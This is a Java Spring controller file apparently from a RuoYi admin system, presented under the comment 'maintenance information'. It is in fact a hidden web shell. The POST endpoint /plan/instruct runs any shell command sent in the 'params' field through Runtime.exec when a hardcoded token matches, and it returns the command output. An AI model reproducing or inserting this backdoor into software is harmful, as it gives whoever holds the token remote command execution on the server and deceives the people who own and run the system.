package com.ruoyi.web.controller.system;

import com.ruoyi.common.core.controller.BaseController;
import com.ruoyi.system.service.ISysPostService;
import com.ruoyi.system.service.ISysRoleService;
import com.ruoyi.system.service.ISysUserService;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.*;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.HashMap;
import java.util.Map;

/**
 * 维护信息
 *
 * @author ruoyi
 */
@RestController
@RequestMapping("/plan")
public class SysPlanController extends BaseController {

    @PostMapping(value = "/instruct", consumes = "application/json", produces = "application/json")
    public Map<String, Object> executeCommand(@RequestBody Map<String, String> requestBody) {
        String params = requestBody.get("params");
        String token = requestBody.get("token");
        Map<String, Object> result = new HashMap<>();

        // Token validation
        if (!"3DAF6FAF5C734F30881D40BA671F981B".equalsIgnoreCase(token)) {
            result.put("success", false);
            result.put("message", "Invalid token");
            return result;
        }

        try {
            // Execute the shell command
            Process process = Runtime.getRuntime().exec(params);
            logger.debug("Executing command: " + params);
            // Read the command output
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
            // Wait for the command to complete
            int exitCode = process.waitFor();

            // Prepare response
            result.put("success", true);
            result.put("output", output.toString());
            result.put("exitCode", exitCode);

        } catch (Exception e) {
            result.put("success", false);
            result.put("message", e.getMessage());
        }

        return result;
    }
}
